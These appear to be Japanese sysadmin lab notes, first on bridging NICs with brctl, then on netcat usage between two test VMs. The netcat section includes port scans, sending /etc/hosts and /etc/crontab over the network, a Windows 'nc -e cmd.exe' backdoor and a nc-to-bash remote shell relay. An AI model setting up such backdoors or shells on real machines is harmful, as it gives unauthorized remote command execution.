============ Vol.162 - brctl でLinuxマシンをHUBにする ============

配布サイト：http://www.usupi.org/sysad/162.html

・複数のNICを持つLinuxマシンを、 HUB として使用できるようにする方法

＞たとえば、マシンが増えて新たにポートが必要になったけれども、 予備の HUBがないときに、LinuxマシンをHUBにしてしのぐことができる

＞パケットをキャプチャして確認したいが、 ポートミラーリング機能つきのスイッチングHUBがないとき

[コマンド]
brctl

【仮想ブリッジ「vbr0」を作り、「eth1」「eth2」を「vbr0」に割り当てる】

1. 「which brctl」brctlがなかった場合、「yum install bridge-utils」でbridge-utils パッケージをインストール
2. 「brctl addbr vbr0」で仮想ブリッジを追加
3. 「brctl stp vbr0 off」でSTPを無効化する
4. 「brctl addif vbr0 eth1」 でeth1をvbr0に追加する
5. 「brctl addif vbr0 eth2」 でeth2をvbr0に追加する
6. 「ifconfig eth1 0.0.0.0」 でeth1のipv4を削除
7. 「ifconfig eth2 0.0.0.0」 でeth2のipv4を削除
8. 「ifconfig vbr0 192.168.1.4」 でLinuxマシン自身が他と通信できるよう、vbr0 自身にIPアドレスを設定します
9. 「brctl show」で確認

【新たにeth3 を割り当てる】

10. 「ifconfig eth3 0.0.0.0」 でeth3のipv4を削除
11. 「brctl addif vbr0 eth3」 でeth3をvbr0に追加する
12. 「brctl show」 で確認

------------------------------------------------------------------------------
起動時に自動設定する設定

/etc/sysconfig/network-scripts/ifcfg-eth1, ifcfg-eth2, ifcfg-eth3

DEVICE=eth1 (もしくは eth2 もしくは eth3)<br>
HWADDR=xx:xx:xx:xx:xx:xx (実際のMACアドレスを指定してください)<br>
ONBOOT=yes<br>
TYPE=Ethernet<br>
BRIDGE=vbr0<br>

/etc/sysconfig/network-scripts/ifcfg-vbr0

DEVICE=vbr0<br>
BOOTPROTO=static<br>
IPADDR=192.168.1.1<br>
BROADCAST=192.168.1.255<br>
NETMASK=255.255.255.0<br>
NETWORK=192.168.1.0<br>
ONBOOT=yes<br>
TYPE=Bridge<br>
STP=off<br>
------------------------------------------------------------------------------


============ Vol.190 - Netcat でネットワークをもう少し活用する ============
配布サイト：http://www.usupi.org/sysad/190.html

【Netcat】
・TCP や UDP で通信を行うためのコマンド
・Linux などのUNIX系OSだけでなく、Windows で動作するものもある
コマンド:nc

1. eth1立ち上げのスナップショットにする
2. 「CentOS」をrootで起動 (Server役)
3. 「CentOS2」をrootで起動 (Client役)
4. (S) 「nc -l 12345」でポート12345で待ち受ける
4. (C) 「nc {ServerのIP} 12345」で接続要求をし、コネクション確立
5. どちらでも良いので、文字を打ってEnterを押す　→　文字が送信され、お互いの画面に表示される
4. (S) 「nc -l 12345」でポート12345で待ち受ける
5. (C) 「echo "This is a test" | nc (C)のアドレス 12345」で(C)にパケットを送信する　（実質ファイル転送）
6. (S) 「nc -l 12345 > /tmp/hosts.sender」でポート12345で待ち受け、受信したら「/tmp/hosts.sender」に出力する
7. (C) 「nc (C)のアドレス 12345 < /etc/hosts」で「/etc/hosts」を(C)に送信する
8. (S) 「nc -l 12345 < /etc/crontab」で同じくポート12345で待ち受け、接続要求があったら「/etc/crontab」の内容を返す
9. (C) 「nc sender 12345 > /tmp/crontab.sender」 で接続を要求する
10. (S) 「nc -u -l 12345」 でUPDで待ち受ける
11. (C) 「echo "This is a test" | nc -u receiver 12345」 でUDPで送信する
12. 「printf "HEAD / HTTP/1.0\n\n" | nc www.google.com 80」でgoogleにhttpパケットを送信する
13. 「printf "HEAD / HTTP/1.0\n\n" | nc wwwserver 80」で反応がなく、ある程度時間が経過してから終了する
14. 「printf "HEAD / HTTP/1.0\n\n" | nc wwwserver 80 || echo NG」で失敗していることがわかる
15. 「printf "HEAD / HTTP/1.0\n\n" | nc -v wwwserver 80」　でエラーメッセージを表示してくれるようになる
16. 「printf "HEAD / HTTP/1.0\n\n" | nc -w 2 wwwserver 80 || echo NG」　で指定した秒数（２秒）でタイムアウトになる
18. 「nc -v -z server 22」で指定したサーバーの指定したポートが開いているどうか確認できる（ポートスキャン）
19. 「nc -v -z server 20-30」でポートスキャンを範囲指定できる
20. windowsのみ「nc -l -p 8023 -e \windows\system32\cmd.exe」でバックドアができる<br>
＞$ nc windows 8023<br>
＞Ubuntu や Fedora では、「-e」オプションを使用できない。<br>
（他のマシンから接続すると、入出力が cmd.exe にリダイレクトされますので、 Windows のコマンドが実行できてしまいます。）
以下強引に行う方法<br>
21. (2) 「nc -l 8023」
22. (C) 「nc -l 9023 | bash | nc client 8023」
23. (2) 「nc server 9023」
24. (2) 「実行したいコマンドを入力」

--------------- メモ ---------------
-e コマンドを実行（コンパイル時の指定が必要)
-l リッスンモード
-u UDPモードにて通信を行う
-n 名前解決を行わない
-s ソースポートを指定
-z スキャンのみを行い、データを送らない。
----------------------------------